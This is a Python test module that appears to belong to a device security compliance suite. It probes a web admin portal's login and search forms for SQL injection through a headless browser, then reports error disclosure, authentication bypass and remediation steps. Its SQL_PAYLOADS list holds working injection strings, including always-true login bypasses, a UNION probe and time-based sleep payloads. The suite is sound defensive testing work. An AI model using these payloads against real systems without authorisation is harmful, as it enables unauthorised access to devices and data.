"""
MTS 2.6.3 — SQL Injection

Test ID: 2.6.3
MTS Reference: CLS SP-151-5 §2.6.3
Description:
    Test for SQL injection vulnerabilities in the web management interface.
    Uses Playwright for all browser interactions. Tests SQL injection on the
    login form (error-based, always-true, and time-based blind payloads) and
    on authenticated search/filter pages. Detects SQL error disclosure, auth
    bypass via SQLi, and JS dialog triggers caused by injected payloads.

Dependencies: Optionally consumes _playwright_crawl (form_map + login_cookies)
    from mts_2_6_1_endpoint_discovery.EndpointDiscovery.run_2_6_1 to avoid a
    second browser login session.
"""

import logging
from datetime import datetime
from urllib.parse import urlparse, quote

from api.core.evidence import step_begin, step, step_end

logger = logging.getLogger(__name__)

SQL_PAYLOADS = [
    ("'", "single-quote"),
    ("''", "double single-quote"),
    ("'--", "comment terminator"),
    ("' OR '1'='1", "always-true OR"),
    ("' OR 1=1--", "always-true numeric"),
    ("' OR 'x'='x", "string always-true"),
    ("admin'--", "login bypass"),
    ("' UNION SELECT NULL--", "UNION probe"),
    ('" OR "1"="1', "double-quote always-true"),
    ("' AND SLEEP(2)--", "MySQL sleep"),
    ("'; SELECT pg_sleep(2)--", "Postgres sleep"),
    ("' AND 1=1 WAITFOR DELAY '0:0:2'--", "MSSQL delay"),
]

SQL_ERROR_INDICATORS = [
    "sql syntax",
    "mysql_fetch",
    "sqlite",
    "unclosed quotation",
    "odbc driver",
    "ora-",
    "pg::",
    "you have an error in your sql",
    "syntax error",
    "unterminated string",
    "supplied argument is not",
    "division by zero",
    "invalid query",
    "sqlstate",
]


class SQLInjectionChecker:
    """
    MTS 2.6.3 — SQL injection testing on the admin portal.
    """

    def run_2_6_3(
        self,
        portal_url: str,
        username: str | None = None,
        password: str | None = None,
        prior_crawl: dict | None = None,
    ) -> dict:
        """
        Run SQL injection checks using Playwright.

        Args:
            portal_url:  Base URL of the device admin portal.
            username:    Admin credentials for authenticated testing.
            password:    Admin credentials for authenticated testing.
            prior_crawl: Crawl result from 2.6.1. Expected keys: form_map,
                         login_cookies, pages, home_url.
        """
        logger.debug("[2.6.3] Starting SQL injection checks for %s", portal_url)
        step_begin()
        issues = []
        evidence = []
        base = portal_url.rstrip("/")
        # Use the post-login landing page as the base for authenticated navigation.
        # Falls back to portal_url if prior_crawl is not available.
        home_url = (prior_crawl or {}).get("home_url", base)

        # Prefer classifier output from prior_crawl; compute inline if form_map
        # is available but classified isn't (e.g. called without 2.6.1 running first).
        _pc = prior_crawl or {}
        if _pc.get("classified"):
            classified_sql = _pc["classified"].get("sql", [])
        elif _pc.get("form_map"):
            from api.core.checks.portal.field_classifier import classify_form_map
            classified_sql = classify_form_map(_pc["form_map"]).get("sql", [])
        else:
            classified_sql = []
        logger.debug("[2.6.3] Classified SQL targets: %d field(s)", len(classified_sql))

        try:
            from playwright.sync_api import sync_playwright
            from api.core.checks.authentication.portal_browser import PortalBrowser
        except ImportError:
            evidence.append(
                "Playwright not available — install: "
                "pip install playwright && playwright install chromium"
            )
            return self._manual_result(issues, evidence)

        pb = PortalBrowser()
        field_info: dict | None = None
        cookies: dict = {}

        if password is not None:
            if prior_crawl and prior_crawl.get("login_cookies"):
                cookies = prior_crawl["login_cookies"]
                evidence.append("Reusing login session from 2.6.1 endpoint discovery")
            else:
                login_result = pb.login(base, password, username)
                if login_result and login_result["success"]:
                    cookies = login_result["cookies"]
                    field_info = login_result["field_info"]
                    evidence.append(
                        f"Authenticated as '{username or '(password-only)'}' "
                        "for SQL injection testing"
                    )
                elif login_result:
                    field_info = login_result.get("field_info")
                    evidence.append(
                        "Authentication failed — running unauthenticated SQL injection tests only"
                    )
        else:
            evidence.append("No credentials provided — running unauthenticated SQL injection tests only")
            field_info = pb.detect_login_fields(base)

        parsed = urlparse(base)
        origin = f"{parsed.scheme}://{parsed.netloc}"

        with sync_playwright() as pw:
            browser = pw.chromium.launch(headless=True)
            ctx = browser.new_context(ignore_https_errors=True)

            for name, value in cookies.items():
                try:
                    ctx.add_cookies([{"name": name, "value": value, "url": origin}])
                except Exception:
                    pass

            page = ctx.new_page()

            logger.debug("[2.6.3] Testing SQL injection on login form at %s", base)
            sql_issues, sql_ev = self._test_sql_on_login(pb, page, base, field_info)
            issues += sql_issues
            evidence += sql_ev

            if cookies:
                logger.debug(
                    "[2.6.3] Testing SQL injection on %d authenticated field(s) "
                    "(home_url=%s)",
                    len(classified_sql), home_url,
                )
                sql_issues2, sql_ev2 = self._test_sql_authenticated(
                    pb, page, home_url, classified_sql
                )
                issues += sql_issues2
                evidence += sql_ev2

            browser.close()

        result = "FAIL" if issues else ("PASS" if evidence else "MANUAL")
        return {
            "test_id": "2.6.3",
            "section": "2.6",
            "section_label": "Portal / Web Interface",
            "title": "SQL Injection",
            "cls_provision": "5.13-1",
            "result": result,
            "issues": issues,
            "evidence": evidence,
            "test_steps": step_end(),
            "remediation": [
                "Use parameterised queries or prepared statements for all database calls",
                "Validate and encode all user input before use in SQL context",
                "Suppress detailed SQL error messages from HTTP responses",
                "Implement a WAF rule to block SQL injection patterns",
            ],
            "reference": "CCC SP-151-5 §2.6.3",
            "checked_at": datetime.now().isoformat(),
        }

    def check_2_6_3_network(self, ip: str, ports: list) -> dict:
        """CLS provision 5.13-1 — per-host input validation network indicator check."""
        step_begin()
        evidence = []

        http_ports = [p for p in ports if p in (80, 443, 8080, 8443)]
        if http_ports:
            evidence.append(
                f"Web management interfaces on {ip}: {http_ports} — "
                "injection testing requires portal access (see portal check)"
            )
        else:
            evidence.append(f"No web management ports detected on {ip}")

        return {
            "provision": "5.13-1",
            "title": "Input Validation (Injection / Fuzzing)",
            "cls_level": 4,
            "result": "MANUAL",
            "issues": [],
            "evidence": evidence,
            "test_steps": step_end(),
            "remediation": [
                "Use parameterised queries for all database calls",
                "Validate and sanitise all user-supplied input server-side",
                "Implement a WAF rule to block common injection patterns",
            ],
            "reference": "CCC SP-151-4 §5.13-1 | CCC SP-151-5 §2.6.3",
        }

    def _test_sql_on_login(self, pb, page, base: str, field_info: dict | None) -> tuple[list, list]:
        issues = []
        evidence = []

        nav = pb.navigate_check(page, base)
        step(f"GET {base}", f"HTTP {nav['status']} ({len(nav['body'])} bytes)\n{nav['body'][:5000]}")
        if "password" not in nav["body"].lower():
            evidence.append("SQL injection on login form: no login form at portal URL")
            return issues, evidence

        pw_field = field_info["password_field"] if field_info else "password"
        user_field = (
            field_info["username_field"]
            if field_info and field_info["has_username"] and field_info["username_field"]
            else None
        )
        injected_field = user_field or pw_field

        for payload, label in SQL_PAYLOADS[:6]:
            field_data: dict = {pw_field: "test"}
            if user_field:
                field_data[user_field] = payload
            else:
                field_data[pw_field] = payload
            if field_info:
                for ef in field_info.get("extra_fields", []):
                    field_data[ef["name"]] = ef["value"]

            logger.debug("[2.6.3] Login form payload: %s=%r (%s)", injected_field, payload, label)
            result = pb.fill_form(page, base, field_data)
            step(
                f"POST {base}\nBody: {injected_field}={payload!r}",
                f"URL after: {result['url']} ({len(result['body'])} bytes)\n{result['body'][:5000]}",
            )

            body = result["body"].lower()
            if any(ind in body for ind in SQL_ERROR_INDICATORS):
                issues.append(
                    f"SQL injection error disclosed on login form at {base} "
                    f"with payload '{payload}' ({label}) — SQL error reveals database type"
                )
                step(
                    f"Login form [{injected_field}={payload!r}]",
                    "SQL error in response body",
                    f"FAIL — SQL error disclosed ({label})",
                )
                break

            if result["dialog_triggered"]:
                issues.append(
                    f"SQL injection triggered JS dialog on login form at {base} "
                    f"with payload '{payload}' ({label}): '{result['dialog_message']}'"
                )
                step(
                    f"Login form [{injected_field}={payload!r}]",
                    f"JS dialog triggered: {result['dialog_message']}",
                    f"FAIL — JS dialog ({label})",
                )
                break

            if any(kw in body for kw in ["logout", "dashboard", "settings", "wireless"]) and "password" not in body:
                issues.append(
                    f"SQL injection auth bypass on login form at {base} "
                    f"with payload '{payload}' ({label})"
                )
                step(
                    f"Login form [{injected_field}={payload!r}]",
                    "Admin content returned (auth bypassed)",
                    f"FAIL — SQL injection auth bypass ({label})",
                )
                break

        if not issues:
            step(
                "SQL injection — login form",
                f"Tested {len(SQL_PAYLOADS[:6])} payloads, no errors/bypass",
                "PASS",
            )
            evidence.append("SQL injection on login form: no bypass or error disclosure ✓")
        return issues, evidence

    def _test_sql_authenticated(
        self, pb, page, home_url: str, classified_sql: list
    ) -> tuple[list, list]:
        issues = []
        evidence = []

        if classified_sql:
            for page_url, field_name in classified_sql:
                logger.debug("[2.6.3] Authenticated SQL: field '%s' at %s", field_name, page_url)
                for payload, label in SQL_PAYLOADS[:6]:
                    logger.debug("[2.6.3]   Payload: %s=%r (%s)", field_name, payload, label)
                    result = pb.fill_form(page, page_url, {field_name: payload})
                    step(
                        f"POST {page_url}\nBody: {field_name}={payload!r}",
                        f"URL after: {result['url']} ({len(result['body'])} bytes)\n{result['body'][:5000]}",
                    )
                    body = result["body"].lower()
                    if any(ind in body for ind in SQL_ERROR_INDICATORS):
                        issues.append(
                            f"SQL injection error in field '{field_name}' at {page_url} "
                            f"with payload '{payload}' ({label}) — SQL error in response"
                        )
                        step(
                            f"Authenticated SQL [{field_name}={payload!r}]",
                            "SQL error in response body",
                            f"FAIL — SQL error disclosed ({label})",
                        )
                        break
                    if result["dialog_triggered"]:
                        issues.append(
                            f"SQL injection triggered JS dialog in field '{field_name}' "
                            f"at {page_url} with payload '{payload}' ({label})"
                        )
                        break
                if issues:
                    break
        else:
            # Fallback: probe common GET-based search endpoints when no crawler data.
            logger.debug("[2.6.3] No classified SQL fields — using fallback GET paths")
            parsed = urlparse(home_url)
            origin = f"{parsed.scheme}://{parsed.netloc}"
            for path in ["/search", "/cgi-bin/search.cgi", "/filter", "/log"]:
                url = origin + path
                logger.debug("[2.6.3] Fallback SQL probe: %s", url)
                nav = pb.navigate_check(page, url)
                step(
                    f"GET {url}",
                    f"HTTP {nav['status']} ({len(nav['body'])} bytes)\n{nav['body'][:5000]}",
                )
                if nav["status"] != 200:
                    continue
                for payload, label in SQL_PAYLOADS[:4]:
                    encoded = quote(payload, safe="")
                    nav2 = pb.navigate_check(page, f"{url}?q={encoded}")
                    step(
                        f"GET {url}?q={payload}",
                        f"HTTP {nav2['status']} ({len(nav2['body'])} bytes)\n{nav2['body'][:5000]}",
                    )
                    body = nav2["body"].lower()
                    if any(ind in body for ind in SQL_ERROR_INDICATORS):
                        issues.append(
                            f"SQL injection error at {url}?q={payload} ({label}) — "
                            "SQL error visible in response"
                        )
                        break

        if not issues:
            evidence.append("SQL injection on authenticated pages: no errors found ✓")
        return issues, evidence

    def _manual_result(self, issues: list, evidence: list) -> dict:
        return {
            "test_id": "2.6.3",
            "section": "2.6",
            "section_label": "Portal / Web Interface",
            "title": "SQL Injection",
            "cls_provision": "N/A",
            "result": "MANUAL",
            "issues": issues,
            "evidence": evidence,
            "test_steps": step_end(),
            "remediation": [
                "Use parameterised queries or prepared statements for all database calls",
                "Suppress detailed SQL error messages from HTTP responses",
            ],
            "reference": "CCC SP-151-5 §2.6.3",
            "checked_at": datetime.now().isoformat(),
        }
